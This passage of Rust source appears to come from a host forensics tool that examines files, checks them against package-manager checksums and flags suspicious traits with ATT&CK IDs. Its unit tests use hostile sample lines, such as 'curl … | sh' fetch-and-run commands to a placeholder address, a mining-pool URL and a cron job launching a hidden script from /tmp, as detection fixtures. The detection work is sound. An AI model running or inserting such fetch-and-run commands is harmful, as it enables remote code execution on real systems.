    let word = |k: &str| line.iter().chain(&kept).find_map(|w| w.strip_prefix(k)?.strip_prefix('='));
    let sum = sum_in_mtree(&kept, &line);
    let files = ctx.root.read_string(&format!("{dir}/files")).unwrap_or_default();
    let config = files.lines().skip_while(|l| *l != "%BACKUP%").skip(1).filter_map(|l| l.split('\t').next()).any(|f| is_it(&format!("/{f}")));
    let at = ctx.root.p(&names[0]);
    let (mut differs, mut mode) = (Vec::new(), None);
    if let Ok(m) = std::fs::symlink_metadata(&at) {
        let is = |k: &str, v: u32| word(k).and_then(|w| w.parse().ok()).is_none_or(|w: u32| w == v);
        if m.is_symlink() {
            let to = std::fs::read_link(&at).unwrap_or_default();
            differs.extend(word("link").filter(|l| !l.is_empty() && to != Path::new(&crate::sys::storage::unescape(l))).map(|_| "link"));
        } else {
            mode = word("mode").and_then(|w| u32::from_str_radix(w, 8).ok());
            differs.extend(mode.filter(|w| *w != m.mode() & 0o7777).map(|_| "mode"));
        }
        differs.extend((!is("uid", m.uid())).then_some("owner").into_iter().chain((!is("gid", m.gid())).then_some("group")));
    }
    Ok(Some(Record { pkg: pkg.into(), sum: sum.map(str::to_string), config, differs, mode }))
}

/// A file's words in an mtree(5), and those that /set gives to every file from there on:
/// "./usr/bin/\133 time=1792848325.0 size=59696 sha256digest=66cf…".
fn in_mtree<'l>(list: &'l str, is_it: &dyn Fn(&str) -> bool) -> (Vec<&'l str>, Vec<&'l str>) {
    let mut kept: Vec<&str> = Vec::new();
    for l in list.lines() {
        let mut w = l.split(' ');
        match w.next() {
            Some("/set") => w.for_each(|w| {
                let name = |w: &str| w.split('=').next().map(str::to_string);
                kept.retain(|k| name(k) != name(w));
                kept.push(w);
            }),
            Some(f) if f.strip_prefix('.').is_some_and(|f| is_it(&crate::sys::storage::unescape(f))) => return (kept, w.collect()),
            _ => {}
        }
    }
    (kept, Vec::new())
}

/// The package of a program that runs from the file `was` and is the file with this device and inode: (what to
/// show, it is the package's, it is the file of that name here).
fn program_s_package(ctx: &Ctx, was: &str, id: (u64, u64)) -> (String, bool, bool) {
    let shown = sanitize(was);
    let same = std::fs::metadata(ctx.root.p(was)).is_ok_and(|m| (m.dev(), m.ino()) == id);
    let package = match ctx.owner(was) {
        Some(Some(p)) if same => return (format!("{p} installed {shown}"), true, true),
        Some(Some(p)) => format!("unknown: the package {p} has a file {shown}, and what runs isn't that file"),
        Some(None) => format!("none: no package installed {shown}"),
        None => "there is no package database to ask".into(),
    };
    (package, false, same)
}

/// The checksum in what [`in_mtree`] gives, the file's own word before what /set says.
fn sum_in_mtree<'l>(kept: &[&'l str], line: &[&'l str]) -> Option<&'l str> {
    ["sha256digest=", "md5digest="].iter().find_map(|k| line.iter().chain(kept).find_map(|w| w.strip_prefix(k)))
}

/// The checksums the packages have on record for these files, (package, path) of each: none where nothing
/// is noted, several where packages share a file (32 and 64 bits). It is for all running programs at once:
/// a question to a package manager for each would take minutes, so rpm is asked once, and what dpkg and
/// pacman keep is read.
pub(super) fn recorded(ctx: &Ctx, files: &[(String, String)]) -> Vec<Vec<String>> {
    let names: Vec<Vec<String>> = files.iter().map(|(_, p)| names_of(&ctx.root, p)).collect();
    let packages: BTreeSet<&str> = files.iter().map(|(p, _)| p.as_str()).collect();
    match ctx.family {
        _ if files.is_empty() => Vec::new(),
        Family::Debian => {
            // PKG.md5sums, or PKG:ARCH.md5sums
            let lists = ctx.list("/var/lib/dpkg/info");
            let of = |pkg: &str| lists.iter().filter_map(|l| l.strip_suffix(".md5sums")).filter(|l| l.split(':').next() == Some(pkg)).map(str::to_string).collect::<Vec<_>>();
            files.iter().zip(&names).map(|((pkg, _), names)| of(pkg).iter().filter_map(|p| recorded_by_dpkg(ctx, p, names).sum).collect()).collect()
        }
        Family::Rhel => {
            let o = ctx.cmd(&["rpm", "-q", "--qf", "[%{FILENAMES}\t%{FILEDIGESTS}\n]", "--"].into_iter().chain(packages).collect::<Vec<_>>());
            let base = |f: &str| f.rsplit('/').next().unwrap_or("").to_string();
            let mut by: HashMap<String, Vec<(&str, &str)>> = HashMap::new();
            for (f, sum) in o.out.lines().filter_map(|l| l.split_once('\t')).filter(|(_, sum)| !sum.is_empty()) {
                by.entry(base(f)).or_default().push((f, sum));
            }
            names.iter().map(|n| { let is_it = same_file(&ctx.root, n); by.get(&base(&n[0])).into_iter().flatten().filter(|(f, _)| is_it(f)).map(|(_, s)| s.to_string()).collect() }).collect()
        }
        Family::Arch => {
            let dirs = ctx.list("/var/lib/pacman/local");
            // NAME-VERSION-RELEASE
            let list = |pkg: &str| dirs.iter().find(|d| d.rsplitn(3, '-').nth(2) == Some(pkg)).map(|d| ctx.cmd(&["gzip", "-dc", "--", &format!("/var/lib/pacman/local/{d}/mtree")]).out).unwrap_or_default();
            let lists: HashMap<&str, String> = packages.into_iter().map(|p| (p, list(p))).collect();
            let sum = |(pkg, names): (&str, &Vec<String>)| { let (kept, line) = in_mtree(&lists[pkg], &same_file(&ctx.root, names)); sum_in_mtree(&kept, &line).filter(|_| !line.is_empty()).map(str::to_string) };
            files.iter().zip(&names).map(|((pkg, _), names)| sum((pkg.as_str(), names)).into_iter().collect()).collect()
        }
        Family::Other => vec![Vec::new(); files.len()],
    }
}

/// Everything about `path`.
pub fn examine(ctx: &Ctx, path: &str) -> Result<Facts, String> {
    let real = on_disk(&ctx.root, path);
    if !path.starts_with('/') {
        return Err("a whole path, please: it starts with /".into());
    }
    let unreadable = |e: std::io::Error| crate::util::unreadable(&sanitize(path), &e);
    // a running program is examined as the kernel has it, whatever became of its file
    let runs = hash::running(&real);
    let m = if runs.is_some() { std::fs::metadata(&real) } else { std::fs::symlink_metadata(&real) }.map_err(unreadable)?;
    // where it is, whatever way led there
    let names = names_of(&ctx.root, path);
    let at = resolved(&ctx.root, path);
    let within = |dirs: &[&str]| dirs.iter().any(|d| at.starts_with(d) || path.starts_with(d));
    let now = crate::util::now_epoch() as i64;
    let st = stat_of(path.to_string(), &m);
    let mut f = Facts { path: sanitize(path), size: m.len(), ..Default::default() };
    let t = m.file_type();
    let mut data: Vec<u8> = Vec::new();
    if t.is_file() {
        let mut h = hash::open_quietly(&real).map_err(unreadable)?;
        if let Some((immutable, _)) = attributes(&h).filter(|(i, a)| *i || *a) {
            f.rights.push(("Attributes".into(), if immutable { "immutable (chattr +i): not even root can change it before that is taken off" } else { "append only (chattr +a)" }.into()));
            f.notes.push(Note { level: Level::Review, what: if immutable { "it is marked immutable" } else { "it is marked append only" }.into(), why: "administrators protect files this way, and intruders theirs against being removed (T1222.002)".into() });
        }
        f.sums = Some(hash::sums(&mut h, HASH_MAX, |b| { let n = b.len().min(INSIDE_MAX.saturating_sub(data.len())); data.extend_from_slice(&b[..n]); Ok(()) }).map_err(unreadable)?);
    }
    let packaged = if let Some(pid) = runs {
        let was = std::fs::read_link(&real).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        let gone = was.ends_with(" (deleted)");
        let was = was.trim_end_matches(" (deleted)").to_string();
        let (package, packaged, same) = program_s_package(ctx, &was, (m.dev(), m.ino()));
        f.package = package;
        f.rights.splice(0..0, [
            ("Runs as".into(), format!("process {pid} ({})", sanitize(&crate::util::read_trim(&format!("/proc/{pid}/comm"))))),
            ("Was at".into(), sanitize(&was)),
            ("Mode".into(), format!("{:04o}, owner {}", m.mode() & 0o7777, m.uid())),
        ]);
        if gone {
            f.notes.push(Note { level: Level::Review, what: "it still runs, but its file was deleted".into(), why: "ordinary after an update of its package; otherwise somebody wanted it gone (T1070.004). Copy it from here before the process ends".into() });
        } else if !same {
            f.notes.push(Note { level: Level::Review, what: format!("what runs isn't the file {} of this system", sanitize(&was)), why: "a container has files of its own; otherwise the file was replaced since it started, or another was put over it with a mount (T1036.005)".into() });
        }
        packaged
    } else {
        let i = crate::sys::fileperm::info(&real).map_err(|e| sanitize(&e))?;
        f.kind = i.kind.clone();
        let (pkg, packaged, notes) = package(ctx, &names, f.sums.as_ref());
        f.package = pkg;
        f.notes.extend(notes);
        f.rights.splice(0..0, crate::sys::fileperm::describe(&i).into_iter().map(|(k, v)| (k, sanitize(&v))));
        f.notes.extend(crate::sys::fileperm::mode_notes(&i, i.mode).into_iter().map(|what| Note { level: if packaged { Level::Info } else { Level::Review }, what, why: String::new() }));
        packaged
    };
    for (n, t, what) in [("Created", st.btime, "born on this file system"), ("Content", st.mtime, "last written; can be set by hand"), ("Metadata", st.ctime, "mode, owner, name or times changed; can't be set by hand"), ("Read", st.atime, "last read, as far as the mount options let it be noted")] {
        f.times.push((format!("{n}: {what}"), if t > 0 { stamp(t) } else { "not kept here".into() }, t));
    }
    f.notes.extend(time_notes(&st, now, packaged, (m.mtime_nsec(), m.ctime_nsec())));

    let temporary = within(&["/tmp/", "/var/tmp/", "/dev/shm/"]);
    if t.is_file() {
        look_inside(&mut f, &data, packaged, m.mode());
        f.used_by = users_of(m.dev(), m.ino());
        if f.used_by.iter().any(|u| u.2.contains("runs it")) && !packaged && temporary {
            f.notes.push(Note { level: Level::Alert, what: "a program that runs from a temporary directory".into(), why: "installed software doesn't live there (T1059, T1036.005)".into() });
        }
    } else if t.is_symlink() {
        let to = std::fs::read_link(&real).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        f.notes.push(Note { level: Level::Info, what: format!("a link to {}", sanitize(&to)), why: "examine that file for its content".into() });
    } else if (t.is_char_device() || t.is_block_device()) && !at.starts_with("/dev/") {
        f.notes.push(Note { level: Level::Review, what: "a device file outside /dev".into(), why: "a way around the rights on the real one, or a hiding place (T1564)".into() });
    }
    // the name it has, not the way it was typed: \xe2\x80\xae is plain text
    let name = real.file_name().unwrap_or_default().as_bytes();
    if !name.is_ascii() || name.ends_with(b" ") || name.starts_with(b" ") || name.iter().any(u8::is_ascii_control) {
        f.notes.push(Note { level: Level::Review, what: format!("its name has unusual characters: \"{}\"", spelled_out(name)), why: "a name made to be overlooked or mistaken for another (T1036.006)".into() });
    }
    if name.starts_with(b".") && within(&["/tmp/", "/var/tmp/", "/dev/", "/usr/", "/bin/", "/lib", "/etc/"]) && !packaged {
        f.notes.push(Note { level: Level::Review, what: if temporary { "a hidden name in a temporary directory" } else { "a hidden name in a system directory" }.into(), why: "ls doesn't show it (T1564.001)".into() });
    }
    let (started_by, more) = starters(ctx, &names);
    f.started_by = started_by;
    f.notes.extend(more.into_iter().map(|h| Note { level: Level::Review, what: format!("{h} has more start-up files than are read here"), why: "one of those left out can name this file; that many are a way to hide one (T1564)".into() }));
    if temporary && let Some((by, _)) = f.started_by.first() {
        f.notes.push(Note { level: Level::Alert, what: format!("{by} starts it from a temporary directory"), why: "nothing that belongs to the system lives there, and anybody can write there (T1053, T1543)".into() });
    }
    f.notes.sort_by_key(|n| n.level);
    Ok(f)
}

/// The inside of a file: what it is, a program's facts, a script's signs, telling strings.
fn look_inside(f: &mut Facts, data: &[u8], packaged: bool, mode: u32) {
    let kind = magic(data);
    let ext = f.path.rsplit('/').next().unwrap_or("").rsplit_once('.').map_or("", |(_, e)| e).to_ascii_lowercase();
    f.kind = kind.to_string();
    let program = kind.starts_with("ELF");
    let cut = (data.len() as u64) < f.size;
    if cut {
        f.notes.push(Note { level: Level::Info, what: format!("only its first {} were looked into", fmt_bytes(data.len() as u64)), why: "the checksums are those of the whole file; what stands behind that part isn't judged here".into() });
    }
    // a program that calls itself a picture or a text
    if (program || kind == "script" || kind.starts_with("Windows")) && matches!(ext.as_str(), "jpg" | "jpeg" | "png" | "gif" | "txt" | "log" | "pdf" | "doc" | "conf" | "css" | "ico" | "svg" | "mp3" | "mp4") {
        f.notes.push(Note { level: Level::Alert, what: format!("it is called .{ext}, but it is a {kind}"), why: "a program under a harmless name (T1036.008)".into() });
    }
    if let Some(mut e) = elf::parse(data) {
        e.cut = cut;
        f.kind = e.kind.clone();
        if e.made_with.contains(&"UPX") {
            f.notes.push(Note { level: if packaged { Level::Info } else { Level::Review }, what: "packed with UPX".into(), why: "it unpacks itself when it runs, so its content can't be read here; `upx -d` on a copy unpacks it (T1027.002)".into() });
        } else if e.overlapping {
            f.notes.push(Note { level: Level::Review, what: "its section table lies: the sections together are longer than the file".into(), why: "no linker writes that: it was changed to mislead or to keep busy whoever examines it (T1027)".into() });
        } else if e.no_sections && !cut {
            f.notes.push(Note { level: Level::Review, what: "it has no section table".into(), why: "every linker writes one: it was taken out, by a packer or against analysis (T1027.002)".into() });
        } else if e.sections.iter().any(|s| s.name == ".text" && s.size > 4096 && s.entropy > 7.4) {
            f.notes.push(Note { level: Level::Review, what: "its code looks compressed or encrypted".into(), why: "machine code has an entropy near 6 bits per byte, this has more than 7.4 (T1027.002)".into() });
        }
        for r in &e.runpath {
            if ["/tmp", "/var/tmp", "/dev/shm", "/home"].iter().any(|d| r.starts_with(d)) || r == "." || r.is_empty() {
                f.notes.push(Note { level: Level::Review, what: format!("it looks for its libraries in {r} first"), why: "whoever can write there can put code into it (T1574.006)".into() });
            }
        }
        // (what UPX packed ends with its own data)
        if e.appended > 4096 && !cut && !packaged && !e.made_with.contains(&"UPX") {
            f.notes.push(Note { level: Level::Review, what: format!("{} follow the end of the program", fmt_bytes(e.appended)), why: "installers and AppImages carry their files this way; so does hidden data (T1027.009)".into() });
        }
        if e.interpreter.is_empty() && e.kind.contains("program") && !packaged && !e.made_with.iter().any(|m| matches!(*m, "Go" | "UPX")) {
            f.notes.push(Note { level: Level::Info, what: "statically linked".into(), why: "it brings its libraries along and runs on any system; ordinary for Go, Rust and busybox, and usual for malware".into() });
        }
        f.elf = Some(e);
    } else if kind == "script" || kind == "text" && mode & 0o111 != 0 {
        let text = String::from_utf8_lossy(data);
        for s in crate::security::script::judge(&text, true) {
            f.notes.push(Note { level: if s.sure { Level::Alert } else { Level::Review }, what: format!("line {}: {}", s.line, s.what), why: "T1059".into() });
        }
    }
    if program || matches!(kind, "script" | "text" | "data") {
        f.inside = telling(data);
    }
    // (not where nobody could be asked)
    if f.package.starts_with("none") && program && mode & 0o6000 != 0 {
        f.notes.push(Note { level: Level::Alert, what: "a setuid or setgid program that no package installed".into(), why: "whoever runs it gets its owner's rights: a common way to come back as root (T1548.001)".into() });
    }
}

/// A file worth examining, and why.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Candidate {
    /// As [`shown`] writes it: [`examine`] takes it like this.
    pub path: String,
    pub why: String,
    pub level: Level,
    pub size: u64,
    /// When its content or rights last changed (its change time can't be set).
    pub changed: i64,
}

/// Such files, and what isn't in the list.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct Candidates {
    pub files: Vec<Candidate>,
    /// Places that weren't read to their end, and accounts that have more such files than are listed.
    pub left_out: Vec<String>,
}

/// So many files of one account are listed; of root's, who fills no list to hide something, so many.
const OF_ONE: usize = 200;
const OF_ROOT: usize = 2000;

/// Files that deserve a look by where they are and what they are: programs in temporary directories,
/// hidden ones where nothing hides, and programs whose file is gone.
pub fn candidates(ctx: &Ctx) -> Candidates {
    // (whose it is, the file); one file has one row, for the first reason
    let mut v: Vec<(u32, Candidate)> = Vec::new();
    let mut add = |uid: u32, path: &str, why: &str, level, size, changed| v.push((uid, Candidate { path: path.into(), why: why.into(), level, size, changed }));
    if ctx.root.is_real() {
        for pid in crate::sys::proc::pids() {
            let exe = std::fs::read_link(format!("/proc/{pid}/exe")).map(|p| shown(&ctx.root, &p)).unwrap_or_default();
            if let (Some(was), Ok(m)) = (exe.strip_suffix(" (deleted)"), std::fs::metadata(format!("/proc/{pid}/exe"))) {
                add(m.uid(), &format!("/proc/{pid}/exe"), &format!("runs, but its file was deleted: {was} (T1070.004; ordinary after an update)"), Level::Review, m.len(), m.mtime());
            }
        }
    }
    let week = crate::util::now_epoch() as i64 - 7 * 86_400;
    let (files, cut) = super::timeline::walk(&ctx.root);
    // whether a package installed it; None: this system can't tell, and nothing is said about packages
    let owned = |p: &str| ctx.owner(p).map(|o| o.is_some());
    for f in files.iter().filter(|f| f.mode & libc::S_IFMT == libc::S_IFREG) {
        let name = f.path.rsplit('/').next().unwrap_or("");
        let exec = f.mode & 0o111 != 0;
        let alone = || owned(&f.path) == Some(false);
        let bin = ["/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/", "/usr/lib/systemd/", "/usr/lib/security/"].iter().any(|d| f.path.starts_with(d));
        let (why, level) = if exec && ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|d| f.path.starts_with(d)) {
            ("a program in a temporary directory (T1059)", Level::Review)
        } else if f.mode & 0o6000 != 0 && exec && alone() {
            ("runs with its owner's rights, and no package installed it (T1548.001)", Level::Alert)
        } else if bin && alone() {
            if f.ctime > week { ("among the system's programs, from no package, and new this week (T1036.005)", Level::Review) } else { ("among the system's programs, but from no package", Level::Info) }
        } else if name.starts_with('.') && bin {
            ("a hidden file among the system's programs (T1564.001)", Level::Alert)
        } else if f.path == "/etc/ld.so.preload" {
            ("loads a library into every program (T1574.006)", Level::Alert)
        } else {
            continue;
        };
        add(f.uid, &f.path, why, level, f.size, f.ctime);
    }
    v.sort_by(|(_, a), (_, b)| a.level.cmp(&b.level).then(b.changed.cmp(&a.changed)));
    // anybody can make any number of such files: each account fills only its own part of the list. Those that
    // this system doesn't know count as one, as an account can have thousands of them in its containers
    let names: std::collections::HashMap<u32, String> = ctx.file("/etc/passwd").unwrap_or_default().lines().filter_map(|l| { let mut f = l.split(':'); Some((f.nth(2)?.parse().ok()?, sanitize(l.split(':').next()?))) }).collect();
    let mut had: std::collections::BTreeMap<Option<u32>, usize> = std::collections::BTreeMap::new();
    let mut left_out: Vec<String> = cut.into_iter().collect();
    v.retain(|(uid, _)| {
        let n = had.entry((*uid == 0 || names.contains_key(uid)).then_some(*uid)).or_default();
        *n += 1;
        *n <= if *uid == 0 { OF_ROOT } else { OF_ONE }
    });
    for (uid, n) in had {
        let most = if uid == Some(0) { OF_ROOT } else { OF_ONE };
        if n > most {
            let whose = uid.map_or("accounts that this system doesn't know".into(), |u| names.get(&u).cloned().unwrap_or_else(|| "root".into()));
            left_out.push(format!("{} more of {whose}: the {most} newest are listed, the worst first", n - most));
        }
    }
    Candidates { files: v.into_iter().map(|(_, c)| c).collect(), left_out }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fsys::Root;

    #[test]
    fn content_says_what_a_file_is() {
        for (b, w) in [(&b"\x7fELF\x02"[..], "ELF program or library"), (b"#!/bin/sh\n", "script"), (b"hello\nworld\n", "text"), (b"", "empty"), (b"\0\x01\x02", "data"), (b"PK\x03\x04", "zip archive (also jar, docx, apk)"), ("grün\n".as_bytes(), "text")] {
            assert_eq!(magic(b), w);
        }
        let mut tar = vec![b'a'; 512];
        tar[257..262].copy_from_slice(b"ustar");
        assert_eq!(magic(&tar), "tar archive");
    }

    #[test]
    fn strings_that_tell() {
        let b = b"\0\0curl -s http://203.0.113.9:8080/x.sh | sh\0\0GLIBC_2.2.5\0/etc/ld.so.preload\0http://203.0.113.9:8080/y\x00127.0.0.1\0stratum+tcp://pool.example:3333\x01";
        let t = telling(b);
        let has = |w: &str, s: &str| t.iter().any(|(a, b)| a.contains(w) && b.contains(s));
        assert!(has("an address", "http://203.0.113.9:8080/x.sh") && has("T1574.006", "/etc/ld.so.preload") && has("T1496.001", "stratum+tcp"), "{t:?}");
        assert_eq!(t.iter().filter(|(w, _)| w == "an address").count(), 2, "one line for one host: {t:?}");
        assert!(!t.iter().any(|(_, s)| s.contains("127.0.0.1")));
        assert!(telling(&[b'a'; 100_000]).is_empty());
    }

    #[test]
    fn times_that_contradict_each_other() {
        let s = |m, c, b| Stat { path: "/x".into(), inode: 1, mode: 0, uid: 0, gid: 0, size: 0, atime: 0, mtime: m, ctime: c, btime: b };
        let n = |s: Stat, p, ns| time_notes(&s, 10_000_000, p, ns).into_iter().map(|n| (n.level, n.why)).collect::<Vec<_>>();
        assert!(n(s(100, 100, 100), false, (5, 5)).is_empty());
        let old = n(s(100, 9_000_000, 9_000_000), false, (0, 7));
        assert!(old.iter().any(|(l, w)| *l == Level::Review && w.contains("T1070.006")), "{old:?}");
        assert!(old.iter().any(|(l, w)| *l == Level::Info && w.contains("touch -d")));
        assert!(!n(s(100, 9_000_000, 9_000_000), true, (0, 7)).iter().any(|(l, _)| *l == Level::Review), "a package's files keep their dates");
        assert!(n(s(99_000_000, 1, 1), false, (1, 1)).iter().any(|(_, w)| w.contains("clock was wrong")));
    }

    #[test]
    fn a_file_is_examined() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-examine-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let put = |p: &str, b: &[u8]| {
            std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
            std::fs::write(root.p(p), b).unwrap();
        };
        put("/tmp/.x.jpg", b"#!/bin/sh\ncurl http://203.0.113.9/a | sh\n");
        put("/etc/cron.d/job", b"# /tmp/.x.jpg\n* * * * * root /tmp/.x.jpg\n* * * * * root /tmp/.x.jpg2\n");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[("dpkg -S -- /tmp/.x.jpg", 1, "")]);
        let f = examine(&ctx, "/tmp/.x.jpg").unwrap();
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!((f.kind.as_str(), f.size), ("script", 41));
        assert_eq!(f.sums.as_ref().unwrap().bytes, 41);
        assert_eq!(f.started_by, [("/etc/cron.d/job:2".to_string(), "* * * * * root /tmp/.x.jpg".to_string())], "its whole name only, not in a comment");
        let why: String = f.notes.iter().map(|n| format!("{} {}\n", n.what, n.why)).collect();
        assert!(why.contains("T1036.008") && why.contains("T1564.001") && why.contains("downloads something"), "{why}");
        assert!(f.notes.is_sorted_by_key(|n| n.level) && f.package.starts_with("none"));
        assert!(examine(&ctx, "x").is_err() && examine(&ctx, "/nothing").is_err());
    }

    /// An empty tree of this name, with /bin and the like as links to /usr, and what puts files into it.
    fn tree(name: &str) -> (Root, impl Fn(&str, &[u8])) {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-examine-{name}-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        for d in ["bin", "sbin", "lib"] {
            std::fs::create_dir_all(root.p(&format!("/usr/{d}"))).unwrap();
            std::os::unix::fs::symlink(format!("usr/{d}"), root.p(&format!("/{d}"))).unwrap();
        }
        let r = root.clone();
        let put = move |p: &str, b: &[u8]| {
            std::fs::create_dir_all(r.p(p).parent().unwrap()).unwrap();
            std::fs::write(r.p(p), b).unwrap();
        };
        (root, put)
    }

    /// The package, the worst level and the notes of a file, asked with these commands.
    fn asked(root: &Root, family: Family, path: &str, cmds: &[(&str, i32, &str)]) -> (String, Option<Level>, String) {
        let f = examine(&Ctx::fake(root.clone(), family, cmds), path).unwrap();
        (f.package.clone(), f.notes.first().map(|n| n.level), f.notes.iter().map(|n| format!("{}: {}\n", n.what, n.why)).collect())
    }

    /// Its package is found by any of its names, whichever the database has, and its content is compared
    /// with what is on record there.
    #[test]
    fn a_file_by_each_of_its_names() {
        let (root, put) = tree("names");
        put("/usr/bin/su", b"test");
        std::fs::set_permissions(root.p("/usr/bin/su"), std::os::unix::fs::PermissionsExt::from_mode(0o4755)).unwrap();
        // 098f6bcd4621d373cade4e832627b4f6 is md5("test")
        put("/var/lib/dpkg/info/util-linux.md5sums", b"098f6bcd4621d373cade4e832627b4f6  usr/bin/su\n");
        for path in ["/bin/su", "/usr/bin/su"] {
            let other = if path == "/bin/su" { "/usr/bin/su" } else { "/bin/su" };
            let ask = format!("dpkg -S -- {path} {other}");
            // Ubuntu 24.04 lists it under /usr, Debian 12 without
            for listed in ["util-linux: /usr/bin/su\n", "util-linux: /bin/su\n"] {
                let (pkg, worst, why) = asked(&root, Family::Debian, path, &[(&ask, 1, listed)]);
                assert_eq!((pkg.as_str(), worst.filter(|l| *l == Level::Alert)), ("util-linux; its content is as installed (dpkg has no record of modes and owners)", None), "{path}: {why}");
            }
        }
        put("/var/lib/dpkg/info/util-linux.md5sums", b"d41d8cd98f00b204e9800998ecf8427e  usr/bin/su\n");
        let (pkg, worst, why) = asked(&root, Family::Debian, "/bin/su", &[("dpkg -S -- /bin/su /usr/bin/su", 1, "util-linux: /usr/bin/su\n")]);
        assert!(pkg.contains("differs") && worst == Some(Level::Alert) && why.contains("T1554"), "{pkg} {why}");
        // rpm finds /bin/su and prints /usr/bin/su; pacman's list is an mtree
        let rpm = "rpm -qf --qf [%{=NAME}\t%{FILENAMES}\t%{FILEDIGESTS}\t%{FILEFLAGS}\t%{FILEVERIFYFLAGS}\t%{FILEMODES:octal}\n] -- /bin/su";
        let sum = |c: char| format!("util-linux\t/usr/bin/mount\t{0}\t0\t4294967295\t0104755\nutil-linux\t/usr/bin/su\t{1}\t0\t4294967295\t0104755\n", "0".repeat(64), if c == 't' { "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08".to_string() } else { "1".repeat(64) });
        let verify = "rpm -Vf --nofiledigest --nodeps --noscripts -- /bin/su";
        assert_eq!(asked(&root, Family::Rhel, "/bin/su", &[(rpm, 0, &sum('t'))]).0, "util-linux; its content is as installed");
        let (pkg, worst, _) = asked(&root, Family::Rhel, "/bin/su", &[(rpm, 0, &sum('x')), (verify, 1, "SM.....T.    /usr/bin/su\n")]);
        assert_eq!((pkg.as_str(), worst), ("util-linux; its content differs from the package's; not as the package has it: mode", Some(Level::Alert)));
        assert_eq!(asked(&root, Family::Rhel, "/bin/su", &[(rpm, 0, &sum('t')), (verify, 1, ".......T.    /usr/bin/su\n")]).0, "util-linux; its content is as installed; not as the package has it: modification time");
        assert!(asked(&root, Family::Rhel, "/bin/su", &[(rpm, 1, "file /bin/su is not owned by any package\n")]).0.starts_with("none"));
        let list = |sum: &str| format!("#mtree\n/set type=file\n./usr/bin/\\133 sha256digest=x\n./usr/bin/su time=1.0 mode=4755 size=4 sha256digest={sum}\n");
        let pacman = |list: &str| asked(&root, Family::Arch, "/bin/su", &[("pacman -Qqo -- /bin/su", 0, "util-linux\n"), ("pacman -Q -- util-linux", 0, "util-linux 2.41-1\n"), ("gzip -dc -- /var/lib/pacman/local/util-linux-2.41-1/mtree", 0, list)]);
        assert_eq!(pacman(&list("9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08")).0, "util-linux; its content is as installed");
        assert_eq!(pacman(&list(&"0".repeat(64))).1, Some(Level::Alert));
        // who can't be asked says nothing about the file
        let (pkg, _, why) = asked(&root, Family::Debian, "/bin/su", &[]);
        assert!(pkg.starts_with("unknown: dpkg can't be asked") && !why.contains("no package installed"), "{pkg} {why}");
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// A configuration file is there to be changed; a path with a pattern's characters is a path; and a file
    /// without a recorded checksum isn't said to be as installed.
    #[test]
    fn what_else_the_database_says() {
        let (root, put) = tree("records");
        put("/etc/bash.bashrc", b"mine");
        put("/usr/bin/[", b"test");
        put("/usr/bin/x", b"test");
        put("/var/lib/dpkg/info/coreutils.md5sums", b"098f6bcd4621d373cade4e832627b4f6  usr/bin/[\n");
        let conf = "dpkg-query -W -f=${Conffiles}\n -- bash";
        let (pkg, worst, _) = asked(&root, Family::Debian, "/etc/bash.bashrc", &[("dpkg -S -- /etc/bash.bashrc", 0, "bash: /etc/bash.bashrc\n"), (conf, 0, "\n /etc/bash.bashrc 3aa8b92d1dd6ddf4daaedc019662f1dc\n /etc/skel/.bashrc 1f98b8f3f3c8f8927eca945d59dcc1c6 obsolete\n")]);
        assert!(pkg.starts_with("bash; a configuration file, changed since") && worst != Some(Level::Alert), "{pkg}");
        assert!(asked(&root, Family::Debian, "/usr/bin/[", &[("dpkg -S -- /usr/bin/\\[ /bin/\\[", 0, "coreutils: /usr/bin/[\n")]).0.starts_with("coreutils; its content is as installed"));
        assert!(asked(&root, Family::Debian, "/usr/bin/x", &[("dpkg -S -- /usr/bin/x /bin/x", 0, "x: /usr/bin/x\n")]).0.contains("nothing on record"));
        // a link's mode reads 0777 and says nothing, and it has no content to compare
        std::os::unix::fs::symlink("x", root.p("/usr/bin/l")).unwrap();
        let (pkg, _, why) = asked(&root, Family::Debian, "/usr/bin/l", &[("dpkg -S -- /usr/bin/l /bin/l", 0, "x: /usr/bin/l\n")]);
        assert!(pkg == "x" && !why.contains("can write"), "{pkg} {why}");
        assert_eq!(asked(&root, Family::Debian, "/usr/bin", &[("dpkg -S -- /usr/bin", 0, "bash, coreutils, dash: /usr/bin\n")]).0, "bash and 2 more");
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// A diverted name isn't its package's file any more: that one has the other name.
    #[test]
    fn diverted_files() {
        let (root, put) = tree("diverted");
        put("/usr/bin/users", b"#!/bin/sh\n");
        put("/usr/bin/users.distrib", b"test");
        put("/var/lib/dpkg/info/coreutils.md5sums", b"098f6bcd4621d373cade4e832627b4f6  usr/bin/users\n");
        let local = "local diversion from: /usr/bin/users\nlocal diversion to: /usr/bin/users.distrib\n";
        let owned = format!("{local}coreutils: /usr/bin/users\n");
        let (here, aside) = ("dpkg -S -- /usr/bin/users /bin/users", "dpkg -S -- /usr/bin/users.distrib /bin/users.distrib");
        let (pkg, worst, why) = asked(&root, Family::Debian, "/usr/bin/users", &[(here, 1, &owned)]);
        assert!(pkg.starts_with("none") && worst == Some(Level::Review) && why.contains("the file of coreutils, which is now /usr/bin/users.distrib (a local diversion)") && why.contains("T1554"), "{pkg} {why}");
        let (pkg, _, why) = asked(&root, Family::Debian, "/usr/bin/users.distrib", &[(aside, 1, local), (here, 1, &owned)]);
        assert!(pkg.starts_with("coreutils; its content is as installed") && why.contains("moved here by a local diversion"), "{pkg} {why}");
        // noted without moving the file: the package's own is still in its place
        put("/usr/bin/users", b"test");
